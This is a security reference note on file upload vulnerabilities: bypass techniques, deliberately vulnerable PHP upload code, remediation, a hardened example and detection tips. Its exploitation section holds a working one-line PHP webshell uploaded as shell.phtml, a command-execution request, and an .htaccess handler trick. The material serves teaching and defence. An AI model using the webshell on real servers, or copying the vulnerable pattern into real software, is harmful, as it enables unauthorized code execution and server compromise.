# File Upload Vulnerabilities

File upload flaws occur when an application accepts a user-supplied file and then stores, serves, or processes it in a way that lets the attacker control code execution, overwrite data, or reach internal systems.

---

## Overview

An upload feature is a deliberate channel for putting attacker-controlled bytes onto a server. That is unavoidable — the vulnerability is never "the application accepts uploads", it is what happens to the file afterwards. Three questions determine the severity of any upload endpoint:

1. **What is validated, and where?** Client-side checks are advisory only. Extension allow-lists, MIME checks, and magic-byte checks each fail differently, and each can be bypassed on its own.
2. **Where is the file stored?** A file written inside the web root and reachable by URL is a fundamentally different risk from one written outside it and served through a gated script.
3. **What processes the file?** Image resizers, document converters, archive extractors, and antivirus engines are all parsers, and a parser reachable by untrusted input is its own attack surface.

The classic outcome is **remote code execution** — upload `shell.php`, request it, run commands. But the class is much broader than webshells: path traversal in the filename overwrites arbitrary files, archive extraction escapes the destination directory (zip-slip), an uploaded `.htaccess` or `web.config` changes how the server interprets *other* files, and an SVG or XML upload turns the parser into an [[XML-eXternal-entity(XXE)-Injection|XXE]] and [[Server-Side-Request-Forgery|SSRF]] primitive.

---

## Attack Surface

| Technique | What it defeats | Outcome |
| --- | --- | --- |
| Extension case and variation (`.pHP`, `.php5`, `.phtml`, `.phar`) | naive deny-lists and case-sensitive comparisons | code execution |
| Double extension (`shell.php.jpg`, `shell.jpg.php`) | checks that read only one extension, or the wrong one | code execution |
| Null-byte and trailing characters in the filename | legacy string handling that truncates before the real extension | code execution |
| `Content-Type` header forgery | MIME validation that trusts the client-declared type | code execution |
| Magic-byte prefixing / polyglot files | signature validation that only inspects the file header | code execution |
| Path traversal in the filename (`../../`) | code that concatenates the supplied name into a path | arbitrary file write / overwrite |
| Configuration-file upload (`.htaccess`, `web.config`) | allow-lists that permit "harmless" extensions | changes interpretation of other uploads |
| Archive extraction escape (zip-slip) | extractors that trust entry paths inside the archive | arbitrary file write |
| Image/document parser exploitation | validation that passed — the file *is* a real image | code execution in the parser |
| SVG / XML upload | image allow-lists that include SVG | XXE, SSRF, stored XSS |
| Upload race (TOCTOU) | scan-then-move designs with a window between the two | execution of a file before it is quarantined |
| Size and quantity abuse | missing limits | denial of service, disk exhaustion |

Each of these is developed in its own note as this module grows; see [[Readme]] for the current index.

---

## Vulnerable Pattern

The archetypal flaw — the supplied filename is trusted, the file lands in the web root, and validation is a deny-list:

```php
<?php
// VULNERABLE — deny-list validation, attacker-controlled path, inside the web root.
$name = $_FILES['avatar']['name'];
$ext  = strtolower(pathinfo($name, PATHINFO_EXTENSION));

if ($ext === 'php') {                       // deny-list: trivially bypassed
    die('Not allowed');
}

move_uploaded_file($_FILES['avatar']['tmp_name'], __DIR__ . '/uploads/' . $name);
echo "Uploaded to /uploads/$name";
```

Three independent defects: the deny-list misses `.phtml`/`.php5`/`.phar`, `$name` is used verbatim so `../` escapes the directory, and `uploads/` is web-reachable so anything written there is directly requestable.

---

## Exploitation

Against the code above, a minimal request that yields command execution:

```http
POST /upload.php HTTP/1.1
Host: target.example
Content-Type: multipart/form-data; boundary=---------------------------1234

-----------------------------1234
Content-Disposition: form-data; name="avatar"; filename="shell.phtml"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
-----------------------------1234--
```

The extension check passes (`phtml` is not `php`), the `Content-Type` is attacker-declared and irrelevant, and the file is written where it can be requested:

```http
GET /uploads/shell.phtml?cmd=id HTTP/1.1
Host: target.example
```

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

If the extension allow-list is strict but `.htaccess` is permitted, the same result comes in two steps — upload a handler directive first, then a file with an allowed extension:

```apache
AddType application/x-httpd-php .jpg
```

> [!warning] Authorized testing only
> Every technique here is documented for use against systems you own or are explicitly authorized to test. Uploading a webshell to a system you do not control is unauthorized access regardless of intent.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Remote code execution | The common outcome; typically leads directly to server compromise |
| Arbitrary file write | Overwrite application code, configuration, cron entries, or authorized keys |
| Stored XSS | HTML or SVG served from the application's own origin |
| SSRF / XXE | Reached through the parser that processes the upload |
| Denial of service | Decompression bombs, disk exhaustion, parser resource consumption |
| Lateral movement | Uploaded content processed by an internal service extends reach beyond the web tier |

---

## Remediation

1. **Allow-list extensions**, never deny-list. Compare against a fixed set of permitted values, case-normalised, and reject everything else.
2. **Generate the stored filename yourself.** Never use any part of the client-supplied name in the path. A random identifier plus the extension you assigned removes traversal and overwrite entirely.
3. **Store outside the web root** and serve through a script that sets `Content-Type` and `Content-Disposition` explicitly. If files must live under the web root, disable script execution for that directory at the server level.
4. **Validate content, not claims.** Check magic bytes and, for images, re-encode the file — a re-encoded image drops appended payloads and most parser exploits.
5. **Enforce limits** on size, count, and rate, and cap decompression ratios for archives.
6. **Sanitise archive entry paths** before extraction; reject any entry that resolves outside the destination directory.
7. **Never serve user content from the application's origin.** A separate domain removes stored-XSS and cookie-theft impact.
8. **Treat parsers as attack surface** — keep image and document libraries patched, run them sandboxed, and disable external entity resolution for anything XML-based.

---

## Secure Example

```php
<?php
declare(strict_types=1);

$allowed = ['jpg' => 'image/jpeg', 'png' => 'image/png', 'gif' => 'image/gif'];

if (!isset($_FILES['avatar']) || $_FILES['avatar']['error'] !== UPLOAD_ERR_OK) {
    http_response_code(400);
    exit('Upload failed');
}
if ($_FILES['avatar']['size'] > 2 * 1024 * 1024) {
    http_response_code(413);
    exit('Too large');
}

// Content-derived type — the client's declared Content-Type is ignored entirely.
$mime = (new finfo(FILEINFO_MIME_TYPE))->file($_FILES['avatar']['tmp_name']);
$ext  = array_search($mime, $allowed, true);
if ($ext === false) {
    http_response_code(415);
    exit('Unsupported file type');
}

// Re-encode: drops appended payloads, EXIF-embedded code, and most parser tricks.
$image = match ($ext) {
    'jpg' => imagecreatefromjpeg($_FILES['avatar']['tmp_name']),
    'png' => imagecreatefrompng($_FILES['avatar']['tmp_name']),
    'gif' => imagecreatefromgif($_FILES['avatar']['tmp_name']),
};
if ($image === false) {
    http_response_code(415);
    exit('Unsupported file type');
}

// Server-generated name, stored outside the web root.
$path = '/var/app/storage/uploads/' . bin2hex(random_bytes(16)) . '.' . $ext;
imagejpeg($image, $path, 85);
imagedestroy($image);
```

The client-supplied filename is never used, the declared MIME type is never trusted, the file is re-encoded rather than merely inspected, and the destination is unreachable by URL.

---

## Detection

- **Application logs** — POSTs to upload endpoints followed shortly by a GET to a path under the upload directory is the signature of a webshell being planted and used. Alert on any request for an executable extension inside an upload path.
- **Filesystem monitoring** — the upload directory should only ever gain files matching the names the application generates. A file with an unexpected extension, or any `.htaccess`/`web.config` appearing there, is a high-confidence indicator.
- **Server configuration as a tripwire** — with execution disabled for the upload directory, an attempt to run an uploaded script produces a distinctive download-or-403 rather than a 200.
- **Egress** — a webshell that succeeds usually leads to outbound connections from the web server to attacker infrastructure; the web tier initiating unexpected outbound traffic is often the clearer signal.
- **Content inspection** — scan stored files asynchronously and quarantine on match, but design for the race: never leave a file reachable while a scan is pending.

---

## References

- [OWASP — Unrestricted File Upload](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
- [OWASP Cheat Sheet Series — File Upload](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [OWASP WSTG — Testing Upload of Unexpected File Types](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/08-Test_Upload_of_Unexpected_File_Types)
- [PortSwigger Web Security Academy — File upload vulnerabilities](https://portswigger.net/web-security/file-upload)

---

## Related

- [[Local-File-Inclusion(LFI)]] — the sibling flaw; upload plus inclusion is a reliable RCE chain even when the upload directory is not executable.
- [[Remote-File-Inclusion(RFI)-Example-in-PHP]] — the remote-source counterpart.
- [[XML-eXternal-entity(XXE)-Injection]] — what an SVG or XML upload becomes when the parser resolves entities.
- [[Server-Side-Request-Forgery]] — reachable through upload processing that fetches URLs.
- [[Race-Conditions-and-TOCTOU]] — the scan-then-move window that lets a file execute before quarantine.
- [[Source-Code-Review-Methodology]] — how to find these flaws white-box by tracing upload sinks.
- [[Misconfiguration-Vulnerabilities]] — server settings that decide whether an uploaded file is executed or served.
